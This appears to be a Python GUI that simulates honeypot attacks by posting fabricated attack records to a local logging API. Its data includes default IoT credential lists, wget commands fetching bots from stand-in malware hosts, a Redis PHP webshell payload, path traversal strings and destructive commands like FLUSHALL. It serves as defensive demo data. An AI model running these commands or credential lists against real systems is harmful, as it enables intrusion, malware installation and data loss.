#!/usr/bin/env python3
"""
Honeypot Attack Simulation GUI
==============================
A visual interface for running attack demonstrations against honeypots.
"""
import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import asyncio
import threading
import random
import httpx
from datetime import datetime
from typing import Optional
import queue

# Configuration
API_URL = "http://localhost:8000"

# Fake source IPs
FAKE_IPS = [
    "185.220.101.{}", "45.227.253.{}", "193.32.162.{}",
    "103.152.118.{}", "198.51.100.{}", "91.240.118.{}"
]

# Port mapping will be fetched from API dynamically
HONEYPOT_PORTS = {}  # Will be populated from API: {"ssh": 22, "telnet": 23, ...}

# Attack data per honeypot type (port will be looked up from HONEYPOT_PORTS)
ATTACK_DATA = {
    "ssh": {
        "name": "SSH Honeypot",
        "default_port": 22,  # Default if API unavailable
        "protocol": "ssh",
        "credentials": [
            ("root", "root"), ("root", "toor"), ("root", "password"),
            ("admin", "admin"), ("admin", "password"), ("pi", "raspberry"),
            ("ubnt", "ubnt"), ("test", "test"), ("oracle", "oracle"),
        ],
        "commands": [
            "uname -a", "cat /etc/passwd", "id", "whoami",
            "wget http://malware.com/bot.sh", "ls -la /root/.ssh/",
        ],
        "attack_types": ["brute_force", "command_execution"],
    },
    "telnet": {
        "name": "Telnet Honeypot",
        "default_port": 23,
        "protocol": "telnet",
        "credentials": [
            ("root", "xc3511"), ("root", "vizxv"), ("admin", "admin"),
            ("root", "888888"), ("root", "default"), ("support", "support"),
            ("root", "juantech"), ("666666", "666666"), ("root", "klv123"),
        ],
        "commands": [
            "/bin/busybox MIRAI", "cat /proc/mounts", "sh", "enable",
            "cd /tmp; wget http://cnc.server/arm7",
        ],
        "attack_types": ["brute_force", "mirai_infection"],
    },
    "http_camera": {
        "name": "IP Camera",
        "default_port": 8080,
        "protocol": "http",
        "credentials": [
            ("admin", "admin"), ("admin", "12345"), ("admin", ""),
            ("root", "root"), ("user", "user"), ("888888", "888888"),
        ],
        "commands": [
            "/cgi-bin/snapshot.cgi", "/onvif/device_service",
            "/admin", "/../../../etc/passwd", "/setup.cgi",
        ],
        "attack_types": ["brute_force", "path_scan", "cve_exploit"],
    },
    "http_router": {
        "name": "Router Admin",
        "default_port": 8081,
        "protocol": "http",
        "credentials": [
            ("admin", "admin"), ("admin", "password"), ("admin", "1234"),
            ("cisco", "cisco"), ("ubnt", "ubnt"), ("root", "root"),
        ],
        "commands": [
            "/backup.cfg", "/rom-0", "/HNAP1/", "/cgi-bin/luci",
            "/goform/login", "/debug.htm",
        ],
        "attack_types": ["brute_force", "config_theft", "dns_hijack"],
    },
    "mysql": {
        "name": "MySQL Database",
        "default_port": 3306,
        "protocol": "mysql",
        "credentials": [
            ("root", ""), ("root", "root"), ("root", "mysql"),
            ("root", "password"), ("admin", "admin"), ("test", "test"),
        ],
        "commands": [
            "SELECT @@version", "SHOW DATABASES", "SELECT * FROM users",
            "DROP TABLE users;--", "SELECT LOAD_FILE('/etc/passwd')",
        ],
        "attack_types": ["brute_force", "sql_injection", "data_exfiltration"],
    },
    "redis": {
        "name": "Redis Server",
        "default_port": 6379,
        "protocol": "redis",
        "credentials": [],
        "commands": [
            "INFO", "KEYS *", "CONFIG GET *", "FLUSHALL",
            "CONFIG SET dir /var/www/html", "SET payload '<?php system($_GET[cmd]); ?>'",
        ],
        "attack_types": ["unauthorized_access", "command_execution", "webshell_upload"],
    },
    "elasticsearch": {
        "name": "Elasticsearch",
        "default_port": 9200,
        "protocol": "elasticsearch",
        "credentials": [],
        "commands": [
            "/_cat/indices", "/_search?q=password", "/_cluster/health",
            "/_all/_search", "DELETE /_all",
        ],
        "attack_types": ["enumeration", "data_search", "rce_attempt"],
    },
    "mqtt": {
        "name": "MQTT Broker",
        "default_port": 1883,
        "protocol": "mqtt",
        "credentials": [
            ("", ""), ("admin", "admin"), ("mqtt", "mqtt"), ("guest", "guest"),
        ],
        "commands": [
            "SUBSCRIBE #", "SUBSCRIBE home/#", "PUBLISH home/alarm/disarm DISARM",
            "SUBSCRIBE $SYS/#",
        ],
        "attack_types": ["connection", "subscription", "malicious_publish"],
    },
    "ftp": {
        "name": "FTP Server",
        "default_port": 21,
        "protocol": "ftp",
        "credentials": [
            ("anonymous", ""), ("anonymous", "guest@"), ("ftp", "ftp"),
            ("admin", "admin"), ("root", "root"), ("user", "user"),
        ],
        "commands": [
            "LIST", "CWD /etc", "RETR /etc/passwd", "STOR shell.php",
            "CWD /../../../root/.ssh",
        ],
        "attack_types": ["brute_force", "anonymous_access", "path_traversal"],
    },
}


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


def fetch_honeypot_ports():
    """Fetch actual honeypot ports from API."""
    global HONEYPOT_PORTS
    try:
        response = httpx.get(f"{API_URL}/api/honeypots", timeout=5.0)
        if response.status_code == 200:
            data = response.json()
            for hp in data.get("honeypots", []):
                hp_type = hp.get("type")
                port = hp.get("port")
                if hp_type and port:
                    HONEYPOT_PORTS[hp_type] = port
            print(f"✓ Loaded honeypot ports: {HONEYPOT_PORTS}")
    except Exception as e:
        print(f"⚠ Could not fetch honeypot ports: {e}")


def get_honeypot_port(honeypot_type: str) -> int:
    """Get port for honeypot type, preferring API value."""
    if honeypot_type in HONEYPOT_PORTS:
        return HONEYPOT_PORTS[honeypot_type]
    return ATTACK_DATA[honeypot_type]["default_port"]


class AttackSimulatorGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("🛡️ Honeypot Attack Simulator")
        self.root.geometry("900x700")
        self.root.configure(bg="#1a1a2e")
        
        # State
        self.running = False
        self.attack_count = 0
        self.message_queue = queue.Queue()
        
        # Style
        self.setup_styles()
        
        # Build UI
        self.create_header()
        self.create_controls()
        self.create_attack_feed()
        self.create_stats()
        self.create_status_bar()
        
        # Start message processor
        self.process_messages()
    
    def setup_styles(self):
        style = ttk.Style()
        style.theme_use('clam')
        
        # Configure colors
        style.configure("TFrame", background="#1a1a2e")
        style.configure("TLabel", background="#1a1a2e", foreground="#eee")
        style.configure("TButton", padding=10)
        style.configure("Header.TLabel", font=("Segoe UI", 24, "bold"), 
                       foreground="#00d9ff", background="#1a1a2e")
        style.configure("Stat.TLabel", font=("Segoe UI", 14), 
                       foreground="#00ff88", background="#1a1a2e")
        style.configure("Attack.TLabel", font=("Consolas", 10),
                       foreground="#ff6b6b", background="#16213e")
    
    def create_header(self):
        header_frame = ttk.Frame(self.root)
        header_frame.pack(fill=tk.X, padx=20, pady=10)
        
        title = ttk.Label(header_frame, text="🛡️ Honeypot Attack Simulator",
                         style="Header.TLabel")
        title.pack(side=tk.LEFT)
        
        self.status_label = ttk.Label(header_frame, text="⏸️ Ready",
                                      font=("Segoe UI", 12), foreground="#888")
        self.status_label.pack(side=tk.RIGHT)
    
    def create_controls(self):
        control_frame = ttk.Frame(self.root)
        control_frame.pack(fill=tk.X, padx=20, pady=10)
        
        # Honeypot selection
        select_frame = ttk.Frame(control_frame)
        select_frame.pack(side=tk.LEFT)
        
        ttk.Label(select_frame, text="Target:", font=("Segoe UI", 11)).pack(side=tk.LEFT, padx=5)
        
        # Only show honeypots that are available from API
        available_types = list(HONEYPOT_PORTS.keys()) if HONEYPOT_PORTS else list(ATTACK_DATA.keys())
        self.honeypot_var = tk.StringVar(value="all")
        honeypot_combo = ttk.Combobox(select_frame, textvariable=self.honeypot_var,
                                       values=["all"] + sorted(available_types),
                                       state="readonly", width=15)
        honeypot_combo.pack(side=tk.LEFT, padx=5)
        
        # Speed selection
        ttk.Label(select_frame, text="Speed:", font=("Segoe UI", 11)).pack(side=tk.LEFT, padx=(20, 5))
        
        self.speed_var = tk.StringVar(value="medium")
        speed_combo = ttk.Combobox(select_frame, textvariable=self.speed_var,
                                   values=["slow", "medium", "fast", "insane"],
                                   state="readonly", width=10)
        speed_combo.pack(side=tk.LEFT, padx=5)
        
        # Attack count
        ttk.Label(select_frame, text="Count:", font=("Segoe UI", 11)).pack(side=tk.LEFT, padx=(20, 5))
        
        self.count_var = tk.StringVar(value="20")
        count_spin = ttk.Spinbox(select_frame, textvariable=self.count_var,
                                 from_=5, to=100, width=5)
        count_spin.pack(side=tk.LEFT, padx=5)
        
        # Buttons
        btn_frame = ttk.Frame(control_frame)
        btn_frame.pack(side=tk.RIGHT)
        
        self.start_btn = tk.Button(btn_frame, text="▶️ Start Attack", 
                                   command=self.start_simulation,
                                   bg="#00ff88", fg="black", font=("Segoe UI", 11, "bold"),
                                   padx=20, pady=5, cursor="hand2")
        self.start_btn.pack(side=tk.LEFT, padx=5)
        
        self.stop_btn = tk.Button(btn_frame, text="⏹️ Stop",
                                  command=self.stop_simulation,
                                  bg="#ff6b6b", fg="white", font=("Segoe UI", 11, "bold"),
                                  padx=20, pady=5, state=tk.DISABLED, cursor="hand2")
        self.stop_btn.pack(side=tk.LEFT, padx=5)
        
        clear_btn = tk.Button(btn_frame, text="🗑️ Clear",
                             command=self.clear_feed,
                             bg="#444", fg="white", font=("Segoe UI", 11),
                             padx=15, pady=5, cursor="hand2")
        clear_btn.pack(side=tk.LEFT, padx=5)
    
    def create_attack_feed(self):
        feed_frame = ttk.Frame(self.root)
        feed_frame.pack(fill=tk.BOTH, expand=True, padx=20, pady=10)
        
        ttk.Label(feed_frame, text="📡 Live Attack Feed", 
                 font=("Segoe UI", 12, "bold")).pack(anchor=tk.W)
        
        # Attack log
        self.attack_feed = scrolledtext.ScrolledText(
            feed_frame, 
            height=20,
            bg="#16213e",
            fg="#00ff88",
            font=("Consolas", 10),
            insertbackground="#00ff88",
            selectbackground="#00d9ff",
            wrap=tk.WORD,
            padx=10,
            pady=10
        )
        self.attack_feed.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # Configure tags for colors
        self.attack_feed.tag_configure("header", foreground="#00d9ff", font=("Consolas", 10, "bold"))
        self.attack_feed.tag_configure("success", foreground="#00ff88")
        self.attack_feed.tag_configure("error", foreground="#ff6b6b")
        self.attack_feed.tag_configure("warning", foreground="#ffcc00")
        self.attack_feed.tag_configure("info", foreground="#888")
        self.attack_feed.tag_configure("ip", foreground="#ff9f43")
        self.attack_feed.tag_configure("creds", foreground="#ee5a24")
        self.attack_feed.tag_configure("command", foreground="#a29bfe")
    
    def create_stats(self):
        stats_frame = ttk.Frame(self.root)
        stats_frame.pack(fill=tk.X, padx=20, pady=5)
        
        # Stats boxes
        self.stat_labels = {}
        stats = [
            ("total", "Total Attacks", "0"),
            ("success", "Successful", "0"),
            ("failed", "Failed", "0"),
            ("rate", "Rate", "0/s"),
        ]
        
        for key, label, value in stats:
            box = tk.Frame(stats_frame, bg="#16213e", padx=20, pady=10)
            box.pack(side=tk.LEFT, expand=True, fill=tk.X, padx=5)
            
            tk.Label(box, text=label, bg="#16213e", fg="#888",
                    font=("Segoe UI", 9)).pack()
            self.stat_labels[key] = tk.Label(box, text=value, bg="#16213e", 
                                             fg="#00ff88", font=("Segoe UI", 18, "bold"))
            self.stat_labels[key].pack()
    
    def create_status_bar(self):
        status_frame = tk.Frame(self.root, bg="#0f0f23")
        status_frame.pack(fill=tk.X, side=tk.BOTTOM)
        
        self.status_text = tk.Label(status_frame, text="Ready to simulate attacks",
                                   bg="#0f0f23", fg="#666", font=("Segoe UI", 9),
                                   padx=10, pady=5)
        self.status_text.pack(side=tk.LEFT)
        
        # Show available honeypots count
        available = len(HONEYPOT_PORTS)
        hp_text = f"Honeypots: {available}" if available > 0 else "⚠️ No honeypots found"
        hp_color = "#00ff88" if available > 0 else "#ff6b6b"
        
        hp_label = tk.Label(status_frame, text=hp_text,
                           bg="#0f0f23", fg=hp_color, font=("Segoe UI", 9),
                           padx=10, pady=5)
        hp_label.pack(side=tk.RIGHT)
        
        api_label = tk.Label(status_frame, text=f"API: {API_URL}",
                            bg="#0f0f23", fg="#444", font=("Segoe UI", 9),
                            padx=10, pady=5)
        api_label.pack(side=tk.RIGHT)
    
    def log_message(self, message: str, tag: str = "info"):
        """Thread-safe message logging."""
        self.message_queue.put((message, tag))
    
    def process_messages(self):
        """Process messages from queue and update UI."""
        try:
            while True:
                message, tag = self.message_queue.get_nowait()
                timestamp = datetime.now().strftime("%H:%M:%S")
                self.attack_feed.insert(tk.END, f"[{timestamp}] ", "info")
                self.attack_feed.insert(tk.END, f"{message}\n", tag)
                self.attack_feed.see(tk.END)
        except queue.Empty:
            pass
        
        # Schedule next check
        self.root.after(50, self.process_messages)
    
    def update_stats(self, total: int, success: int, failed: int, rate: float):
        """Update statistics display."""
        self.stat_labels["total"].config(text=str(total))
        self.stat_labels["success"].config(text=str(success))
        self.stat_labels["failed"].config(text=str(failed))
        self.stat_labels["rate"].config(text=f"{rate:.1f}/s")
    
    def start_simulation(self):
        """Start the attack simulation."""
        self.running = True
        self.start_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        self.status_label.config(text="🔴 Running", foreground="#ff6b6b")
        self.status_text.config(text="Simulation in progress...")
        
        # Get settings
        target = self.honeypot_var.get()
        speed = self.speed_var.get()
        count = int(self.count_var.get())
        
        # Start simulation thread
        thread = threading.Thread(target=self.run_simulation_thread,
                                 args=(target, speed, count), daemon=True)
        thread.start()
    
    def stop_simulation(self):
        """Stop the attack simulation."""
        self.running = False
        self.start_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.status_label.config(text="⏸️ Stopped", foreground="#888")
        self.status_text.config(text="Simulation stopped by user")
        self.log_message("⏹️ Simulation stopped", "warning")
    
    def clear_feed(self):
        """Clear the attack feed."""
        self.attack_feed.delete(1.0, tk.END)
        self.attack_count = 0
        self.update_stats(0, 0, 0, 0)
    
    def run_simulation_thread(self, target: str, speed: str, count: int):
        """Run simulation in background thread."""
        asyncio.run(self.simulate_attacks(target, speed, count))
    
    async def simulate_attacks(self, target: str, speed: str, count: int):
        """Main simulation logic."""
        # Speed settings (delay in seconds)
        speed_delays = {
            "slow": (1.0, 2.0),
            "medium": (0.3, 0.8),
            "fast": (0.1, 0.3),
            "insane": (0.02, 0.1),
        }
        min_delay, max_delay = speed_delays[speed]
        
        # Get targets
        if target == "all":
            targets = list(ATTACK_DATA.keys())
        else:
            targets = [target]
        
        self.log_message(f"🚀 Starting attack simulation", "header")
        self.log_message(f"   Target: {target} | Speed: {speed} | Count: {count}", "info")
        self.log_message("=" * 50, "info")
        
        success_count = 0
        failed_count = 0
        start_time = datetime.now()
        
        for i in range(count):
            if not self.running:
                break
            
            # Select random target if "all"
            current_target = random.choice(targets)
            data = ATTACK_DATA[current_target]
            
            # Generate attack
            source_ip = random_ip()
            attack_type = random.choice(data["attack_types"])
            
            # Build attack payload - use actual port from API
            honeypot_port = get_honeypot_port(current_target)
            attack_payload = {
                "honeypot_port": honeypot_port,
                "source_ip": source_ip,
                "source_port": random.randint(30000, 65000),
                "attack_type": attack_type,
                "protocol": data["protocol"],
            }
            
            # Add credentials if available
            if data["credentials"] and random.random() < 0.7:
                creds = random.choice(data["credentials"])
                attack_payload["credentials"] = {"username": creds[0], "password": creds[1]}
            
            # Add command if available
            if data["commands"] and random.random() < 0.5:
                attack_payload["command"] = random.choice(data["commands"])
            
            # Send attack
            success = await self.send_attack(attack_payload, data["name"], source_ip, attack_type)
            
            if success:
                success_count += 1
            else:
                failed_count += 1
            
            # Update stats
            elapsed = (datetime.now() - start_time).total_seconds()
            rate = (success_count + failed_count) / max(elapsed, 0.1)
            self.root.after(0, lambda s=success_count, f=failed_count, r=rate: 
                          self.update_stats(s+f, s, f, r))
            
            # Delay
            await asyncio.sleep(random.uniform(min_delay, max_delay))
        
        # Done
        self.log_message("=" * 50, "info")
        self.log_message(f"✅ Simulation complete: {success_count} successful, {failed_count} failed", "header")
        
        self.root.after(0, self.simulation_complete)
    
    async def send_attack(self, payload: dict, honeypot_name: str, 
                         source_ip: str, attack_type: str) -> bool:
        """Send attack to API."""
        try:
            async with httpx.AsyncClient(timeout=5.0) as client:
                response = await client.post(f"{API_URL}/api/attacks/log", json=payload)
                
                if response.status_code == 201:
                    # Format nice log message
                    msg = f"🎯 {honeypot_name:<15} | "
                    msg += f"{source_ip:<18} | "
                    msg += f"{attack_type}"
                    
                    if "credentials" in payload:
                        creds = payload["credentials"]
                        user = creds["username"] or "(empty)"
                        pwd = creds["password"] or "(empty)"
                        msg += f" | {user}:{pwd}"
                    
                    self.log_message(msg, "success")
                    return True
                else:
                    self.log_message(f"❌ Failed: {honeypot_name} (HTTP {response.status_code})", "error")
                    return False
                    
        except Exception as e:
            self.log_message(f"❌ Error: {str(e)[:50]}", "error")
            return False
    
    def simulation_complete(self):
        """Called when simulation finishes."""
        self.running = False
        self.start_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.status_label.config(text="✅ Complete", foreground="#00ff88")
        self.status_text.config(text="Simulation completed successfully")


def main():
    # Fetch honeypot ports from API first
    print("🔄 Fetching honeypot configuration from API...")
    fetch_honeypot_ports()
    
    root = tk.Tk()
    
    # Set icon (optional)
    try:
        root.iconbitmap(default='')
    except:
        pass
    
    app = AttackSimulatorGUI(root)
    root.mainloop()


if __name__ == "__main__":
    main()
